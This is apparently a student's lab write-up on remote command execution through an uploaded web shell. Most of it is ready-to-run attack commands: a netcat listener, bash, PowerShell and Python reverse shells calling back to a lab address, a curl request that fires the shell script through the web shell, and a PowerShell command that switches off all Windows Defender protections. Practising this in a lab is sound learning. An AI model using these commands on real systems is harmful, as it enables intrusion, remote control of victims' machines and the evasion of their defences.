In this lab we used a listening server to remotely use an uploaded web shell. Same server, Pippin, along with some others.

## Netcat

So first, we need to know how to take advantage of our shells. No matter where we upload them, here's how we can use them.

`nc -nvlp 4449`

`nvlp` is for netcat to not resolve specific domain names, activating verbose printing, listening and doing so on a specific port. We used 4449.

## Uploaded Shell

First, a script.

`/bin/bash -i >& /dev/tcp/10.0.17.123/4449 -0>&1`

This allows us to use bash, so we can echo it locally and upload it to a vulnerable server, or just create it on the server. We should also give it all permissions with `chmod 777`

`curl "http://10.0.5.25/upload/waycheisback.php?cmd=./wayychelmao.sh"  

Here, we use our web shell to execute this bash script, and we will now be able to use it on the terminal we're using to listen on the port.

## Windows

If we have access to a target windows machine, we can use *command prompt* to execute a remote PowerShell command.

`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.123',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; 
while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = 
(iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = 
([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

Windows defender will block this. I could have used the gui, where you can turn off Real-time Protection under Security.

OR YOU CAN BE COOL.

`Set-MpPreference -DisableIntrusionPreventionSystem $true -DisableIOAVProtection $true -DisableRealtimeMonitoring $true -DisableScriptScanning $true -EnableControlledFolderAccess Disabled -EnableNetworkProtection AuditMode -Force -MAPSReporting Disabled -SubmitSamplesConsent NeverSend`

This disables it from PowerShell.

Congrats, you can now remotely use PowerShell on your machine.

## Python

Finally, I used a python script on a target machine to give us access remotely.

`python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.123",4449));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`

Reflection:

This was a fun one, but actually getting a handle on how to do it was a bit of a pain. Remote execution has some very wonderful implications.